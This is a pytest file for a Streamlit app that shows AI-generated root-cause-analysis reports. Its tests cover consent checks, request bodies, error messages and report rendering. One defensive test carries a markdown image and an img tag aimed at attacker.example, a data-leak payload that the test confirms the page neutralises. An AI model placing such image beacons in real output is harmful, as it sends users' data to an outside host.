from __future__ import annotations

import json
from pathlib import Path
from typing import Any

import httpx
import pytest
from streamlit.testing.v1 import AppTest

ROOT = Path(__file__).resolve().parents[2]
APP = ROOT / "src" / "rca_agent" / "ui" / "app.py"
TICKET = json.loads((ROOT / "data" / "sample_tickets" / "PAY-101.json").read_text("utf-8"))

SUSPECT = {
    "stage": "company resolution",
    "observation_ids": ["aaaaaaaaaaaaaaa2"],
    "evidence": ["candidate ids all 10417"],
    "why": "one id repeated three times",
    "confidence": "medium",
    "check_next": ["Open gate.company_resolution in Langfuse"],
}
ANALYSIS = {
    "summary": "Company resolution looks wrong.",
    "suspects": [SUSPECT],
    "ready_for_phase3": True,
    "missing_info": [],
    "traces": [
        {
            "file": "t.json",
            "trace_id": "7c67",
            "session_id": "s1",
            "name": "chat",
            "steps": 9,
            "total_latency_s": 4.0,
            "outcome": "interrupt",
        }
    ],
    "warnings": [],
    "digest": "TRACE 7c67 ...",
    "redactions": 0,
    "llm": None,
}
CULPRIT = {
    "stage": "company resolution",
    "observation_ids": ["aaaaaaaaaaaaaaa2"],
    "why": "one id repeated three times",
    "confidence": "medium",
    "check_next": [],
    "session_ids": ["s1"],
    "engineer_notes": [],
}
OPENAI = {
    "provider": "openai",
    "fallback_used": False,
    "fallback_reason": None,
    "attempts": [{"provider": "openai", "ok": True, "error": None}],
}
NVIDIA = {
    "provider": "nvidia",
    "fallback_used": True,
    "fallback_reason": "openai failed (rate limit)",
    "attempts": [
        {"provider": "openai", "ok": False, "error": "rate limit"},
        {"provider": "nvidia", "ok": True, "error": None},
    ],
}
REPOS = {"source": "sample", "repos": ["ai-supervisor"], "providers": ["openai", "nvidia"]}
REPORT = {
    "summary": "The gate merged different companies into one.",
    "root_cause": "candidate_ids reads parent_id, so every company gets the same id.",
    "confidence": "high",
    "hypotheses": [
        {
            "title": "parent id used as company id",
            "explanation": "All matches share one parent.",
            "confidence": "high",
            "trace_evidence": ["entity_resolution_candidate_ids: [10417]"],
            "code": [
                {
                    "repo": "ai-supervisor",
                    "path": "supervisor/gates/company_resolution.py",
                    "start_line": 12,
                    "end_line": 14,
                    "quote": "m['parent_id']",
                }
            ],
            "commits": ["abcdef1234"],
        }
    ],
    "suggested_fix": "Use the company's own id.",
    "not_proven": ["Whether older tickets are affected"],
    "next_checks": ["Re-run the failing question"],
    "files_read": [
        {
            "repo": "ai-supervisor",
            "path": "supervisor/gates/company_resolution.py",
            "ref": "main",
            "start_line": 1,
            "end_line": 40,
        }
    ],
    "refs": ["ai-supervisor@main@abcdef1"],
    "related_pull_requests": ["PR #7 Fix gate ids"],
    "warnings": ["Dropped the citation x.py:1-2: the quote is not in those lines."],
    "redactions": 2,
    "rounds": 1,
    "llm": [OPENAI, NVIDIA],
    "markdown": "# Root cause analysis\n\nThe gate merged different companies into one.\n",
}


class FakeResponse:
    def __init__(self, data: Any, status: int = 200) -> None:
        self._data = data
        self.status_code = status
        self.text = data if isinstance(data, str) else json.dumps(data)

    def raise_for_status(self) -> None:
        if self.status_code >= 400:
            request = httpx.Request("POST", "http://x")
            raise httpx.HTTPStatusError(
                "bad", request=request, response=httpx.Response(self.status_code, text=self.text)
            )

    def json(self) -> Any:
        return self._data


class Api:
    def __init__(self) -> None:
        self.posts: list[tuple[str, Any, float | None]] = []
        health = {"status": "ok", "dev_mode": True, "openai_configured": True}
        self.routes: dict[tuple[str, str], FakeResponse] = {
            ("GET", "/health"): FakeResponse({**health, "providers": ["openai"]}),
            ("GET", "/tickets"): FakeResponse(
                [{"key": "PAY-101", "title": TICKET["title"], "status": "To Do", "project": "PAY"}]
            ),
            ("GET", "/tickets/PAY-101"): FakeResponse(TICKET),
            ("GET", "/tickets/PAY-101/code-repos"): FakeResponse(REPOS),
            ("POST", "/tickets/PAY-101/rca"): FakeResponse(REPORT),
        }

    def __call__(self, method: str, url: str, **kwargs: Any) -> FakeResponse:
        path = "/" + url.split("://", 1)[1].split("/", 1)[1]
        if method == "POST":
            self.posts.append((path, kwargs.get("json"), kwargs.get("timeout")))
        return self.routes[(method, path)]

    def rca_posts(self) -> list[tuple[str, Any, float | None]]:
        return [p for p in self.posts if p[0].endswith("/rca")]


@pytest.fixture
def api(monkeypatch: pytest.MonkeyPatch) -> Api:
    fake = Api()
    monkeypatch.setattr(httpx, "request", fake)
    return fake


def confirmed(**extra: Any) -> AppTest:
    at = AppTest.from_file(str(APP), default_timeout=30)
    at.session_state["trace_key"] = "PAY-101"
    at.session_state["trace_analysis"] = ANALYSIS
    at.session_state["trace_suspects"] = ANALYSIS["suspects"]
    at.session_state["trace_ready"] = True
    at.session_state["trace_turns"] = []
    at.session_state["trace_context"] = "Acme store sales"
    at.session_state["confirmed_culprit"] = CULPRIT
    for name, value in extra.items():
        at.session_state[name] = value
    at.run()
    assert not at.exception
    return at


def button(at: AppTest, label: str) -> Any:
    return next(b for b in at.button if b.label == label)


def text(at: AppTest) -> str:
    return " ".join(m.value for m in at.markdown)


def test_after_confirming_the_engineer_sees_the_repos_and_a_consent_box(api: Api) -> None:
    at = confirmed()
    assert "ai-supervisor" in text(at)
    consent = at.checkbox(key="rca_consent_PAY-101")
    assert consent.value is False
    assert "OpenAI" in consent.label and "NVIDIA" in consent.label
    assert "ai-supervisor" in consent.label
    at.text_area(key="rca_hints_PAY-101")
    assert any(b.label == "Generate RCA" for b in at.button)
    assert api.rca_posts() == []


def test_generating_without_consent_shows_an_error_and_posts_nothing(api: Api) -> None:
    at = confirmed()
    button(at, "Generate RCA").click().run()
    assert at.error and "Tick the box" in at.error[0].value
    assert api.rca_posts() == [] and "rca_report" not in at.session_state


def test_generate_posts_the_culprit_hints_and_consent_then_shows_the_report(api: Api) -> None:
    at = confirmed()
    at.checkbox(key="rca_consent_PAY-101").check()
    at.text_area(key="rca_hints_PAY-101").set_value("look at gates/company_resolution.py")
    at.run()
    button(at, "Generate RCA").click().run()
    assert not at.exception
    (path, body, timeout) = api.rca_posts()[-1]
    assert path == "/tickets/PAY-101/rca" and timeout == 600.0
    assert body == {
        "culprit": CULPRIT,
        "digest": "TRACE 7c67 ...",
        "summary": "Company resolution looks wrong.",
        "context": "Acme store sales",
        "hints": "look at gates/company_resolution.py",
        "allow_code_to_ai": True,
    }
    shown = text(at)
    assert "candidate_ids reads parent_id" in shown and "high" in shown
    assert "parent id used as company id" in shown
    assert "supervisor/gates/company_resolution.py" in shown and "12-14" in shown
    assert "abcdef1234" in shown and "Use the company's own id." in shown
    assert "Whether older tickets are affected" in shown and "Re-run the failing question" in shown
    assert "PR #7 Fix gate ids" in shown
    assert any("ai-supervisor@main@abcdef1" in c.value for c in at.caption)
    assert any("the quote is not in those lines" in w.value for w in at.warning)
    assert any("NVIDIA fallback" in w.value for w in at.warning)
    assert at.session_state["rca_report"]["markdown"].startswith("# Root cause analysis")
    assert any("# Root cause analysis" in c.value for c in at.get("code"))


def test_a_project_without_repos_says_how_to_map_them(api: Api) -> None:
    api.routes[("GET", "/tickets/PAY-101/code-repos")] = FakeResponse({**REPOS, "repos": []})
    at = confirmed()
    assert any("PROJECT_REPO_MAP" in w.value for w in at.warning)
    assert not any(b.label == "Generate RCA" for b in at.button)


def test_an_rca_error_is_shown_and_keeps_the_page(api: Api) -> None:
    api.routes[("POST", "/tickets/PAY-101/rca")] = FakeResponse("Bitbucket denied access", 502)
    at = confirmed()
    at.checkbox(key="rca_consent_PAY-101").check().run()
    button(at, "Generate RCA").click().run()
    assert not at.exception
    assert at.error and "502" in at.error[0].value and "Bitbucket denied" in at.error[0].value
    assert "rca_report" not in at.session_state


def test_a_code_repos_error_hides_the_button_and_says_why(api: Api) -> None:
    api.routes[("GET", "/tickets/PAY-101/code-repos")] = FakeResponse("No code source", 502)
    at = confirmed()
    assert at.error and "No code source" in at.error[0].value
    assert not any(b.label == "Generate RCA" for b in at.button)


def test_confirming_again_clears_the_old_report(api: Api) -> None:
    at = confirmed(rca_report=REPORT)
    assert "candidate_ids reads parent_id" in text(at)
    button(at, "Confirm culprit").click().run()
    assert "rca_report" not in at.session_state


def test_the_report_is_cleared_when_the_ticket_changes(api: Api) -> None:
    at = confirmed(trace_key="OTHER-1", rca_report=REPORT)
    assert "rca_report" not in at.session_state


def test_ai_text_cannot_load_images_in_the_page(api: Api) -> None:
    import re

    evil = "look ![x](https://attacker.example/?d=1) <img src=x>"
    report = {
        **REPORT,
        "summary": evil,
        "root_cause": evil,
        "suggested_fix": evil,
        "warnings": [evil],
        "not_proven": [evil],
        "hypotheses": [{**REPORT["hypotheses"][0], "title": evil, "explanation": evil}],
    }
    at = confirmed(rca_report=report)
    shown = [m.value for m in at.markdown] + [w.value for w in at.warning]
    assert any("attacker.example" in value for value in shown)  # still readable
    assert not any(re.search(r"(?<!\\)!\[", value) or "<img" in value for value in shown)


def test_the_report_opens_with_a_summary_row(api: Api) -> None:
    at = confirmed(rca_report=REPORT)
    metrics = {m.label: m.value for m in at.metric}
    assert metrics == {
        "Confidence": "High",
        "Hypotheses": "1",
        "Code ranges read": "1",
        "AI calls": "2",
    }


def test_the_engineer_gets_a_toast_when_the_rca_is_ready(api: Api) -> None:
    at = confirmed()
    at.checkbox(key="rca_consent_PAY-101").check().run()
    button(at, "Generate RCA").click().run()
    assert any("RCA ready" in t.value for t in at.toast)


def test_the_engineer_gets_a_toast_when_the_culprit_is_confirmed(api: Api) -> None:
    at = AppTest.from_file(str(APP), default_timeout=30)
    at.session_state["trace_key"] = "PAY-101"
    at.session_state["trace_analysis"] = ANALYSIS
    at.session_state["trace_suspects"] = ANALYSIS["suspects"]
    at.session_state["trace_turns"] = []
    at.run()
    button(at, "Confirm culprit").click().run()
    assert any("Culprit confirmed" in t.value for t in at.toast)
